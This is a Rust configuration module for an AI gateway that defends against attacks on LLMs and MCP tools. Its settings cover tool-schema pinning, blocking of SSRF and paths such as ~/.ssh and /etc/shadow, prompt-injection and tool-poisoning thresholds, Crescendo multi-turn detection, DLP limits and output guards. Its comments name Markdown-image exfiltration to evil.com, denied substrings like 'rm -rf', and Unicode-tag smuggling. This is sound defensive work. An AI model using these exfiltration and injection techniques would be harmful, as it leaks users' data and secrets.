use std::collections::BTreeMap;

use serde::{Deserialize, Serialize};

use super::{GatewayMode, ServerProfile, default_true};
use crate::detector::EntityKind;
use crate::policy::{
    ConfidentialityLevel, IntegrityLevel, PolicyProfile, ToolCapability, ToolPolicyRule,
    TrifectaAction,
};

/// Safe HITL Active Learning & Bounded Threshold Advisor configuration (strictly opt-in).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LearningConfig {
    /// Disabled by default for strict zero-retention privacy.
    #[serde(default)]
    pub enabled: bool,
    /// Separate JSONL log storing ONLY pre-anonymized HITL feedback records (0 raw PII).
    #[serde(default = "default_learning_feedback_path")]
    pub feedback_jsonl_path: Option<String>,
    /// Minimum labeled samples per team before recommending a threshold shift.
    #[serde(default = "default_learning_min_samples")]
    pub min_samples_for_recommendation: usize,
    /// Hard floor for recommended Tier-1 thresholds (never relaxes below 0.65).
    #[serde(default = "default_learning_min_threshold")]
    pub min_safe_threshold: f32,
    /// Hard ceiling for recommended Tier-1 thresholds (never weakens above 0.90).
    #[serde(default = "default_learning_max_threshold")]
    pub max_safe_threshold: f32,
}

fn default_learning_feedback_path() -> Option<String> {
    Some("aegis-learning-feedback.jsonl".to_string())
}

fn default_learning_min_samples() -> usize {
    5
}

fn default_learning_min_threshold() -> f32 {
    0.65
}

fn default_learning_max_threshold() -> f32 {
    0.90
}

impl Default for LearningConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            feedback_jsonl_path: default_learning_feedback_path(),
            min_samples_for_recommendation: default_learning_min_samples(),
            min_safe_threshold: default_learning_min_threshold(),
            max_safe_threshold: default_learning_max_threshold(),
        }
    }
}

/// Tier-1 local neural semantic detector configuration (ONNX INT8 via `ort`, 0 MiB VRAM by default).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SemanticConfig {
    /// Disabled by default until a trained ONNX model is configured.
    #[serde(default)]
    pub enabled: bool,
    /// Path to `aegis-encoder-v1` ONNX model file.
    #[serde(default = "default_semantic_model_path")]
    pub model_path: String,
    /// Path to HuggingFace `tokenizer.json`.
    #[serde(default = "default_semantic_tokenizer_path")]
    pub tokenizer_path: String,
    /// Optional companion `aegis_model_meta.json` (temperature scaling & label config).
    #[serde(default)]
    pub meta_path: Option<String>,
    /// Execution provider: `"cpu"` (0 MiB VRAM, recommended alongside Basalt).
    #[serde(default = "default_semantic_ep")]
    pub execution_provider: String,
    /// Intra-op CPU threads strictly bounded so Basalt workers on CPU are never starved.
    #[serde(default = "default_semantic_threads")]
    pub intra_op_threads: usize,
    /// Max concurrent ONNX inferences (prevents CPU oversubscription under bursts).
    #[serde(default = "default_semantic_concurrency")]
    pub max_concurrent_inferences: usize,
    /// Hard anti-DoS cap on sliding windows per payload.
    #[serde(default = "default_semantic_max_windows")]
    pub max_windows_per_request: usize,
    /// Minimum softmax confidence to emit a Tier-1 NER entity span.
    #[serde(default = "default_ner_threshold")]
    pub ner_confidence_threshold: f32,
    /// Fail-closed if Tier-1 inference fails on a request when enabled.
    #[serde(default = "default_true")]
    pub fail_closed_on_error: bool,
}

fn default_semantic_model_path() -> String {
    "models/aegis-encoder-v1-int8.onnx".to_string()
}

fn default_semantic_tokenizer_path() -> String {
    "models/tokenizer.json".to_string()
}

fn default_semantic_ep() -> String {
    "cpu".to_string()
}

fn default_semantic_threads() -> usize {
    3
}

fn default_semantic_concurrency() -> usize {
    2
}

fn default_semantic_max_windows() -> usize {
    16
}

fn default_ner_threshold() -> f32 {
    0.78
}

impl Default for SemanticConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            model_path: default_semantic_model_path(),
            tokenizer_path: default_semantic_tokenizer_path(),
            meta_path: None,
            execution_provider: default_semantic_ep(),
            intra_op_threads: default_semantic_threads(),
            max_concurrent_inferences: default_semantic_concurrency(),
            max_windows_per_request: default_semantic_max_windows(),
            ner_confidence_threshold: default_ner_threshold(),
            fail_closed_on_error: true,
        }
    }
}

/// Zero-Exposure managed secret broker configuration.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct VaultSecretsConfig {
    #[serde(default)]
    pub managed_secrets: Vec<ManagedSecretConfig>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ManagedSecretConfig {
    /// Opaque synthetic handle exposed to agents/LLMs (e.g. `aegis_sec_github_01`).
    pub handle: String,
    /// Environment variable containing the real secret value.
    #[serde(default)]
    pub env_source: Option<String>,
    /// Optional inline value (for local dev/testing only; prefer `env_source` in production).
    #[serde(default)]
    pub value: Option<String>,
    /// MCP server IDs authorized to receive this secret (empty = any server if tool/host match).
    #[serde(default)]
    pub allowed_servers: Vec<String>,
    /// Tool names authorized to receive this secret (empty = any tool on allowed servers).
    #[serde(default)]
    pub allowed_tools: Vec<String>,
    /// Destination hostnames allowed if the tool arguments contain URLs.
    #[serde(default)]
    pub allowed_hosts: Vec<String>,
}

/// MCP Firewall configuration (protects STDIO `mcp-wrap` and Streamable HTTP `/mcp/{server}`).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpConfig {
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Pin tool schemas cryptographically (BLAKE3) on first `tools/list` (TOFU).
    #[serde(default = "default_true")]
    pub pin_tools_on_first_seen: bool,
    /// Reject/quarantine tools whose description or schema mutates after pinning (anti Rug-Pull).
    #[serde(default = "default_true")]
    pub reject_on_pin_mismatch: bool,
    /// Reject `tools/call` for any tool not previously seen and verified in `tools/list`.
    #[serde(default = "default_true")]
    pub reject_unpinned_calls: bool,
    /// Block server-initiated reverse requests (`sampling/createMessage`, `elicitation/create`) by default.
    #[serde(default = "default_true")]
    pub block_server_sampling: bool,
    /// Block path traversal, sensitive host files (~/.ssh, /etc/shadow, .aws), and SSRF targets in arguments.
    #[serde(default = "default_true")]
    pub block_ssrf_and_traversal: bool,
    /// Maximum allowed byte length of a single tool description (anti context-stuffing / poisoning).
    #[serde(default = "default_max_tool_desc_bytes")]
    pub max_tool_description_bytes: usize,
    /// Anonymize PII/secrets returned inside MCP `tools/call` responses before sending to LLM.
    #[serde(default = "default_true")]
    pub anonymize_tool_responses: bool,
    /// Optional path to persist cryptographic tool pins across restarts.
    #[serde(default)]
    pub pins_file: Option<String>,
    /// Per-server MCP security policies & HTTP upstream URLs.
    #[serde(default)]
    pub servers: BTreeMap<String, McpServerConfig>,
}

fn default_max_tool_desc_bytes() -> usize {
    4096
}

impl Default for McpConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            pin_tools_on_first_seen: true,
            reject_on_pin_mismatch: true,
            reject_unpinned_calls: true,
            block_server_sampling: true,
            block_ssrf_and_traversal: true,
            max_tool_description_bytes: default_max_tool_desc_bytes(),
            anonymize_tool_responses: true,
            pins_file: None,
            servers: BTreeMap::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpServerConfig {
    /// Upstream HTTP endpoint for Streamable HTTP MCP proxying (`POST /mcp/{server_id}`).
    #[serde(default)]
    pub upstream_url: Option<String>,
    /// Integrity level of data returned by this server (defaults to `untrusted_external`).
    #[serde(default = "default_untrusted_integrity")]
    pub trust_level: IntegrityLevel,
    /// Minimum confidentiality level assigned to data returned by this server.
    #[serde(default)]
    pub confidentiality: Option<ConfidentialityLevel>,
    /// Default capabilities attributed to tools exposed by this server.
    #[serde(default)]
    pub capabilities: Vec<ToolCapability>,
    /// Allow this server to send reverse `sampling/createMessage` requests (default false).
    #[serde(default)]
    pub allow_sampling: bool,
    /// Explicit tool allowlist (empty = allow all clean pinned tools not in `denied_tools`).
    #[serde(default)]
    pub allowed_tools: Vec<String>,
    /// Explicit tool denylist.
    #[serde(default)]
    pub denied_tools: Vec<String>,
    /// Tools on this server that ALWAYS require Human-in-the-Loop approval.
    #[serde(default)]
    pub require_hitl_tools: Vec<String>,
    /// Allowed URL hostnames for egress arguments sent to this server (empty = apply SSRF block only).
    #[serde(default)]
    pub allowed_egress_hosts: Vec<String>,
    /// Deterministic per-tool / per-argument guardrail policies (e.g. `sql_read_only`, branch denylists).
    #[serde(default)]
    pub tool_arg_policies: BTreeMap<String, ToolArgPolicy>,
    #[serde(default)]
    pub api_key: Option<String>,
    #[serde(default)]
    pub api_key_env: Option<String>,
    #[serde(default = "default_mcp_timeout_ms")]
    pub request_timeout_ms: u64,
}

/// Deterministic argument-level policy rule for a specific MCP tool parameter (dot-path key).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ToolArgRule {
    /// Exact allowlist of permitted string values (case-insensitive). Empty = unrestricted.
    #[serde(default)]
    pub allowed_values: Vec<String>,
    /// Exact denylist of forbidden string values (case-insensitive), e.g. `["main", "master"]`.
    #[serde(default)]
    pub denied_values: Vec<String>,
    /// Forbidden substrings (case-insensitive), e.g. `["--force", "-f", "rm -rf"]`.
    #[serde(default)]
    pub denied_substrings: Vec<String>,
    /// Required prefixes (e.g. `["/workspace/", "/docs/"]`). Empty = unrestricted.
    #[serde(default)]
    pub allowed_prefixes: Vec<String>,
    /// Maximum allowed character/byte length of the string value.
    #[serde(default)]
    pub max_length: Option<usize>,
    /// Pure-Rust SQL read-only lexer check (allows SELECT/WITH/EXPLAIN/SHOW; blocks DML/DDL/multi-statement).
    #[serde(default)]
    pub sql_read_only: bool,
    /// Escalate violations of this argument rule to HITL instead of immediate Deny.
    #[serde(default)]
    pub require_hitl_on_violation: bool,
}

/// Per-tool container of deterministic argument policies inside `[mcp.servers.<id>.tool_arg_policies.<tool>]`.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ToolArgPolicy {
    /// Map of JSON argument path (e.g. `"query"` or `"options.branch"`) to deterministic rule.
    #[serde(default)]
    pub args: BTreeMap<String, ToolArgRule>,
    /// Default escalation mode when any rule in this tool policy is violated.
    #[serde(default)]
    pub require_hitl_on_violation: bool,
}

fn default_untrusted_integrity() -> IntegrityLevel {
    IntegrityLevel::UntrustedExternal
}

fn default_mcp_timeout_ms() -> u64 {
    60_000
}

impl Default for McpServerConfig {
    fn default() -> Self {
        Self {
            upstream_url: None,
            trust_level: IntegrityLevel::UntrustedExternal,
            confidentiality: None,
            capabilities: Vec::new(),
            allow_sampling: false,
            allowed_tools: Vec::new(),
            denied_tools: Vec::new(),
            require_hitl_tools: Vec::new(),
            allowed_egress_hosts: Vec::new(),
            tool_arg_policies: BTreeMap::new(),
            api_key: None,
            api_key_env: None,
            request_timeout_ms: default_mcp_timeout_ms(),
        }
    }
}

impl McpServerConfig {
    pub fn resolved_api_key(&self) -> Option<String> {
        if let Some(ref k) = self.api_key
            && !k.is_empty()
        {
            return Some(k.clone());
        }
        if let Some(ref env_name) = self.api_key_env
            && let Ok(val) = std::env::var(env_name)
            && !val.is_empty()
        {
            return Some(val);
        }
        None
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PolicyConfig {
    #[serde(default)]
    pub profile: PolicyProfile,
    /// Deterministic Lethal Trifecta breaker: Confidential + Untrusted + High-Risk Sink.
    #[serde(default = "default_true")]
    pub enforce_lethal_trifecta: bool,
    #[serde(default)]
    pub trifecta_action: TrifectaAction,
    /// Timeout in seconds for Human-in-the-Loop (HITL) approval requests (fail-closed on expiry).
    #[serde(default = "default_hitl_timeout_secs")]
    pub hitl_timeout_secs: u64,
    /// Block invisible Unicode Tag smuggling (U+E0000..=U+E007F) and BiDi Trojan Source controls.
    #[serde(default = "default_true")]
    pub block_invisible_unicode: bool,
    #[serde(default = "default_injection_threshold")]
    pub injection_block_threshold: f32,
    #[serde(default = "default_tool_poisoning_threshold")]
    pub tool_poisoning_block_threshold: f32,
    #[serde(default = "default_vault_ttl_secs")]
    pub session_ttl_secs: u64,
    #[serde(default = "default_max_policy_sessions")]
    pub max_sessions: usize,
    /// Explicit per-tool trust levels & capabilities (overrides heuristic classifier).
    #[serde(default)]
    pub tools: BTreeMap<String, ToolPolicyRule>,
    /// Per-department / per-team security policies, model allowlists, and daily FinOps token budgets.
    #[serde(default)]
    pub teams: BTreeMap<String, TeamPolicyConfig>,
    /// Output Guardrails (anti Markdown image exfiltration + novel secret leak scrubbing).
    #[serde(default)]
    pub output_guard: OutputGuardConfig,
    /// Multi-turn conversational defense (Crescendo leaky-bucket risk accumulator & Split-Payload window).
    #[serde(default)]
    pub multi_turn: MultiTurnConfig,
}

/// Multi-turn conversational security configuration (Crescendo & Split-Payload detection).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MultiTurnConfig {
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Maximum recent turns kept in the bounded sliding window per session (default 6).
    #[serde(default = "default_multi_turn_window")]
    pub window_turns: usize,
    /// Maximum characters stored per turn fragment (default 512).
    #[serde(default = "default_multi_turn_max_chars")]
    pub max_chars_per_turn: usize,
    /// Benign score floor below which turns contribute 0.0 cumulative risk (default 0.25).
    #[serde(default = "default_multi_turn_floor")]
    pub risk_floor: f32,
    /// Exponential decay factor applied per turn (default 0.70).
    #[serde(default = "default_multi_turn_decay")]
    pub risk_decay: f32,
    /// Cumulative leaky-bucket risk threshold that triggers Crescendo mitigation (default 1.20).
    #[serde(default = "default_multi_turn_threshold")]
    pub cumulative_risk_threshold: f32,
    /// Minimum single-turn Tier-1 score that triggers selective joined-window Tier-1 scan (default 0.20).
    #[serde(default = "default_multi_turn_split_trigger")]
    pub split_payload_tier1_trigger: f32,
    /// Enforcement action when multi-turn Crescendo or Split-Payload triggers (`deny` | `require_hitl` | `audit_only`).
    #[serde(default)]
    pub action: TrifectaAction,
}

fn default_multi_turn_window() -> usize {
    6
}
fn default_multi_turn_max_chars() -> usize {
    512
}
fn default_multi_turn_floor() -> f32 {
    0.25
}
fn default_multi_turn_decay() -> f32 {
    0.70
}
fn default_multi_turn_threshold() -> f32 {
    1.20
}
fn default_multi_turn_split_trigger() -> f32 {
    0.20
}

impl Default for MultiTurnConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            window_turns: default_multi_turn_window(),
            max_chars_per_turn: default_multi_turn_max_chars(),
            risk_floor: default_multi_turn_floor(),
            risk_decay: default_multi_turn_decay(),
            cumulative_risk_threshold: default_multi_turn_threshold(),
            split_payload_tier1_trigger: default_multi_turn_split_trigger(),
            action: TrifectaAction::Deny,
        }
    }
}

/// Action taken by Output Guardrails when a leak or Markdown exfiltration vector is detected in LLM output.
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum OutputGuardAction {
    /// Neutralize the dangerous image/secret in-place while preserving the useful answer (default).
    #[default]
    Redact,
    /// Hard-block the response (HTTP 403 / SSE error event).
    Block,
    /// Log & alert only without modifying output.
    AuditOnly,
}

/// Output Guardrails configuration protecting against LLM-emitted Markdown exfiltration & novel secrets.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OutputGuardConfig {
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Protect against `![alt](https://evil.com/px?data=...)` Markdown image exfiltration.
    #[serde(default = "default_true")]
    pub block_markdown_exfil: bool,
    /// Action when Markdown image exfiltration is detected (`redact` | `block` | `audit_only`).
    #[serde(default)]
    pub markdown_exfil_action: OutputGuardAction,
    /// Hostnames allowed inside Markdown images without triggering exfiltration guard.
    #[serde(default)]
    pub allowed_image_hosts: Vec<String>,
    /// Scrub/block novel credentials (`AKIA`, `ghp_`, PEM, `sk-`, JWT, URI creds) emitted by the LLM
    /// that were NOT sent by the user in the current session.
    #[serde(default = "default_true")]
    pub guard_novel_secrets: bool,
    #[serde(default)]
    pub novel_secret_action: OutputGuardAction,
}

impl Default for OutputGuardConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            block_markdown_exfil: true,
            markdown_exfil_action: OutputGuardAction::Redact,
            allowed_image_hosts: Vec::new(),
            guard_novel_secrets: true,
            novel_secret_action: OutputGuardAction::Redact,
        }
    }
}

/// Document & Attachment DLP configuration (CSV, JSON, DOCX, XLSX, PPTX, PDF — pure Rust, 0 VRAM).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DlpConfig {
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Maximum raw attachment size accepted for inspection (default 10 MiB).
    #[serde(default = "default_dlp_max_doc_bytes")]
    pub max_document_bytes: usize,
    /// Maximum total uncompressed bytes across ZIP entries in DOCX/XLSX/PPTX (anti-Zip-Bomb, default 20 MiB).
    #[serde(default = "default_dlp_max_uncompressed_bytes")]
    pub max_uncompressed_bytes: usize,
    /// Maximum allowed compression ratio before flagging a Zip-Bomb (default 100.0).
    #[serde(default = "default_dlp_max_compression_ratio")]
    pub max_compression_ratio: f64,
    /// Maximum entries inside an OOXML ZIP archive (default 200).
    #[serde(default = "default_dlp_max_zip_entries")]
    pub max_zip_entries: usize,
    /// Maximum PDF pages to inspect (default 200).
    #[serde(default = "default_dlp_max_pdf_pages")]
    pub max_pdf_pages: usize,
    /// Maximum PII/entity hits allowed in a single uploaded document before triggering bulk exfiltration block (0 = unlimited).
    #[serde(default = "default_dlp_max_entities")]
    pub max_entities_per_document: usize,
    /// Strictly block any uploaded document containing embedded secrets (PEM, AKIA, ghp_, sk-, JWT, URI creds).
    #[serde(default = "default_true")]
    pub block_embedded_secrets: bool,
    /// Scan extracted document text with Tier-1 / anti-evasion for hidden XPIA and arm Untrusted IFC taint.
    #[serde(default = "default_true")]
    pub scan_documents_for_xpia: bool,
    /// Whether to allow attachments whose text layer cannot be extracted (e.g., scanned image-only PDF or encrypted PDF).
    /// Defaults to `None` -> `false` (fail-closed) in `profile = "production"`, `true` in `profile = "dev"`.
    #[serde(default)]
    pub allow_unreadable_attachments: Option<bool>,
    /// Multimodal Vision / Image DLP policy (OpenAI `image_url`, Anthropic `image`, Gemini `inlineData`).
    #[serde(default)]
    pub vision: VisionDlpConfig,
}

/// Policy action for raster/vector images uploaded to multimodal Vision LLMs.
#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum VisionDlpAction {
    /// Inspect magic bytes, anti-pixel-bomb bounds, SVG scripts, and EXIF/tEXt/XMP metadata, then allow.
    #[default]
    Allow,
    /// Block all image uploads outright (e.g. for clinical/financial teams).
    Block,
    /// Require an attached local CPU OCR engine (`ImageOcrEngine`); fail-closed in production if absent.
    OcrInspect,
}

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum OcrBackendKind {
    /// No Layer-B OCR attached (Layer-A pure-Rust structural/metadata inspection only).
    #[default]
    None,
    /// Call a local/sidecar HTTP OCR service (`POST ocr_endpoint` with image bytes).
    Http,
    /// Invoke a local OCR binary directly via stdin/stdout without a shell (e.g. `tesseract`).
    Command,
}

/// Multimodal Vision DLP configuration (pure-Rust Layer A + pluggable CPU OCR Layer B).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VisionDlpConfig {
    #[serde(default = "default_true")]
    pub enabled: bool,
    #[serde(default)]
    pub action: VisionDlpAction,
    /// Maximum raw image size in bytes (default 10 MiB).
    #[serde(default = "default_dlp_max_doc_bytes")]
    pub max_image_bytes: usize,
    /// Maximum image pixel count (`width * height`, anti-pixel-bomb, default 25 MP).
    #[serde(default = "default_vision_max_pixels")]
    pub max_image_pixels: u64,
    /// Maximum number of images inspected per request (default 8).
    #[serde(default = "default_vision_max_images")]
    pub max_images_per_request: usize,
    /// Scan PNG `tEXt`/`iTXt`, JPEG `COM`/`APP1` (EXIF/XMP), and SVG text with Tier-0/Tier-1 DLP & XPIA.
    #[serde(default = "default_true")]
    pub scan_metadata_for_pii_and_xpia: bool,
    /// Block SVG images containing `<script`, event handlers, or XML `<!ENTITY` (anti XSS/XXE).
    #[serde(default = "default_true")]
    pub block_svg_scripts: bool,
    /// Block remote `https://` image URLs that the gateway cannot inspect in transit.
    /// Defaults to `None` -> `true` in `production`, `false` in `dev`.
    #[serde(default)]
    pub block_external_image_urls: Option<bool>,
    /// Arm `UntrustedExternal` IFC taint whenever an image enters a Vision conversation.
    #[serde(default = "default_true")]
    pub arm_untrusted_taint_on_image: bool,
    /// Layer-B opt-in CPU OCR backend (`none` | `http` | `command`).
    #[serde(default)]
    pub ocr_backend: OcrBackendKind,
    /// Local/sidecar HTTP OCR endpoint (required when `ocr_backend = "http"`).
    #[serde(default)]
    pub ocr_endpoint: Option<String>,
    /// Optional environment variable holding Bearer token for `ocr_endpoint`.
    #[serde(default)]
    pub ocr_api_key_env: Option<String>,
    /// Local OCR binary invoked directly without `/bin/sh` (default `"tesseract"`).
    #[serde(default = "default_ocr_command_bin")]
    pub ocr_command_bin: String,
    /// Arguments passed to `ocr_command_bin` (default `["stdin", "stdout", "-l", "spa+eng", "--psm", "6"]`).
    #[serde(default = "default_ocr_command_args")]
    pub ocr_command_args: Vec<String>,
    /// Hard wall-clock timeout per OCR call in milliseconds (default 5000, range 250..=30000).
    #[serde(default = "default_ocr_timeout_ms")]
    pub ocr_timeout_ms: u64,
    /// Maximum extracted OCR characters kept for Tier-0/Tier-1 inspection (default 32768).
    #[serde(default = "default_ocr_max_output_chars")]
    pub ocr_max_output_chars: usize,
    /// Maximum concurrent OCR calls (CPU DoS guard, default 2).
    #[serde(default = "default_ocr_max_concurrent")]
    pub ocr_max_concurrent: usize,
}

fn default_vision_max_pixels() -> u64 {
    25_000_000
}
fn default_vision_max_images() -> usize {
    8
}
fn default_ocr_command_bin() -> String {
    "tesseract".to_string()
}
fn default_ocr_command_args() -> Vec<String> {
    vec![
        "stdin".to_string(),
        "stdout".to_string(),
        "-l".to_string(),
        "spa+eng".to_string(),
        "--psm".to_string(),
        "6".to_string(),
    ]
}
fn default_ocr_timeout_ms() -> u64 {
    5000
}
fn default_ocr_max_output_chars() -> usize {
    32_768
}
fn default_ocr_max_concurrent() -> usize {
    2
}

impl Default for VisionDlpConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            action: VisionDlpAction::Allow,
            max_image_bytes: default_dlp_max_doc_bytes(),
            max_image_pixels: default_vision_max_pixels(),
            max_images_per_request: default_vision_max_images(),
            scan_metadata_for_pii_and_xpia: true,
            block_svg_scripts: true,
            block_external_image_urls: None,
            arm_untrusted_taint_on_image: true,
            ocr_backend: OcrBackendKind::None,
            ocr_endpoint: None,
            ocr_api_key_env: None,
            ocr_command_bin: default_ocr_command_bin(),
            ocr_command_args: default_ocr_command_args(),
            ocr_timeout_ms: default_ocr_timeout_ms(),
            ocr_max_output_chars: default_ocr_max_output_chars(),
            ocr_max_concurrent: default_ocr_max_concurrent(),
        }
    }
}

impl VisionDlpConfig {
    pub fn effective_block_external_urls(&self, profile: ServerProfile) -> bool {
        self.block_external_image_urls
            .unwrap_or(profile == ServerProfile::Production)
    }
}

fn default_dlp_max_doc_bytes() -> usize {
    10 * 1024 * 1024
}
fn default_dlp_max_uncompressed_bytes() -> usize {
    20 * 1024 * 1024
}
fn default_dlp_max_compression_ratio() -> f64 {
    100.0
}
fn default_dlp_max_zip_entries() -> usize {
    200
}
fn default_dlp_max_pdf_pages() -> usize {
    200
}
fn default_dlp_max_entities() -> usize {
    10
}

impl Default for DlpConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            max_document_bytes: default_dlp_max_doc_bytes(),
            max_uncompressed_bytes: default_dlp_max_uncompressed_bytes(),
            max_compression_ratio: default_dlp_max_compression_ratio(),
            max_zip_entries: default_dlp_max_zip_entries(),
            max_pdf_pages: default_dlp_max_pdf_pages(),
            max_entities_per_document: default_dlp_max_entities(),
            block_embedded_secrets: true,
            scan_documents_for_xpia: true,
            allow_unreadable_attachments: None,
            vision: VisionDlpConfig::default(),
        }
    }
}

impl DlpConfig {
    /// Effective fail-closed setting for unreadable attachments (false in Production unless explicitly overridden).
    pub fn effective_allow_unreadable(&self, profile: ServerProfile) -> bool {
        self.allow_unreadable_attachments
            .unwrap_or(profile != ServerProfile::Production)
    }
}

/// Optional per-team DLP policy overrides (e.g. for authorized security-audit / pentest teams).
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct TeamDlpOverride {
    #[serde(default)]
    pub max_entities_per_document: Option<usize>,
    #[serde(default)]
    pub block_embedded_secrets: Option<bool>,
    #[serde(default)]
    pub allow_unreadable_attachments: Option<bool>,
    #[serde(default)]
    pub vision_action: Option<VisionDlpAction>,
    #[serde(default)]
    pub block_external_image_urls: Option<bool>,
}

/// Per-team policy overrides & FinOps daily token budget.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct TeamPolicyConfig {
    /// Forces gateway mode (`anonymize` / `hybrid`); user cannot downgrade via `X-GW-Mode`.
    #[serde(default)]
    pub force_mode: Option<GatewayMode>,
    /// Additional entity kinds that force diversion to `local_upstream` in `hybrid` mode.
    #[serde(default)]
    pub local_only_entities: Vec<EntityKind>,
    /// Optional model allowlist for this team (empty = all configured models allowed).
    #[serde(default)]
    pub allowed_models: Vec<String>,
    /// Optional tool denylist strictly forbidden for this team.
    #[serde(default)]
    pub denied_tools: Vec<String>,
    /// Override Lethal Trifecta action for this team (e.g. `deny` for clinical or contractors).
    #[serde(default)]
    pub trifecta_action: Option<TrifectaAction>,
    /// Daily UTC token budget (`prompt + completion`). `None` or `Some(0)` = unlimited (still tracked for FinOps).
    #[serde(default)]
    pub daily_token_budget: Option<u64>,
    /// Optional per-team document DLP overrides.
    #[serde(default)]
    pub dlp: Option<TeamDlpOverride>,
    /// Cybersecurity audit / pentest firm profile: direct human prompts (`role = "user"`) that trigger
    /// Tier-1 injection heuristics (e.g. pasting CVEs/payloads for a client report) are audited instead
    /// of blocked, while PII/secret anonymization, tool-output XPIA, MCP pinning, and IFC Lethal Trifecta
    /// remain 100% strictly enforced.
    #[serde(default)]
    pub security_audit_mode: bool,
}

impl TeamPolicyConfig {
    /// Effective finite budget (`None` means unlimited).
    pub fn finite_budget(&self) -> Option<u64> {
        self.daily_token_budget.filter(|&b| b > 0)
    }

    pub fn is_model_allowed(&self, model: &str) -> bool {
        self.allowed_models.is_empty() || self.allowed_models.iter().any(|m| m == model)
    }

    pub fn is_tool_denied(&self, tool_name: &str) -> bool {
        self.denied_tools
            .iter()
            .any(|t| t.eq_ignore_ascii_case(tool_name))
    }
}

fn default_injection_threshold() -> f32 {
    0.85
}

fn default_tool_poisoning_threshold() -> f32 {
    0.80
}

fn default_max_policy_sessions() -> usize {
    4096
}

fn default_hitl_timeout_secs() -> u64 {
    120
}

impl Default for PolicyConfig {
    fn default() -> Self {
        Self {
            profile: PolicyProfile::default(),
            enforce_lethal_trifecta: true,
            trifecta_action: TrifectaAction::default(),
            hitl_timeout_secs: default_hitl_timeout_secs(),
            block_invisible_unicode: true,
            injection_block_threshold: default_injection_threshold(),
            tool_poisoning_block_threshold: default_tool_poisoning_threshold(),
            session_ttl_secs: default_vault_ttl_secs(),
            max_sessions: default_max_policy_sessions(),
            tools: BTreeMap::new(),
            teams: BTreeMap::new(),
            output_guard: OutputGuardConfig::default(),
            multi_turn: MultiTurnConfig::default(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AnonymizerConfig {
    #[serde(default = "default_true")]
    pub format_preserving_ips: bool,
    #[serde(default = "default_true")]
    pub format_preserving_emails: bool,
    #[serde(default = "default_vault_ttl_secs")]
    pub vault_ttl_secs: u64,
    #[serde(default = "default_internal_domains")]
    pub internal_domains: Vec<String>,
    #[serde(default)]
    pub custom_terms: Vec<String>,
}

fn default_vault_ttl_secs() -> u64 {
    1800
}

fn default_internal_domains() -> Vec<String> {
    vec![
        ".local".to_string(),
        ".corp".to_string(),
        ".internal".to_string(),
        ".lan".to_string(),
    ]
}

impl Default for AnonymizerConfig {
    fn default() -> Self {
        Self {
            format_preserving_ips: true,
            format_preserving_emails: true,
            vault_ttl_secs: default_vault_ttl_secs(),
            internal_domains: default_internal_domains(),
            custom_terms: Vec::new(),
        }
    }
}

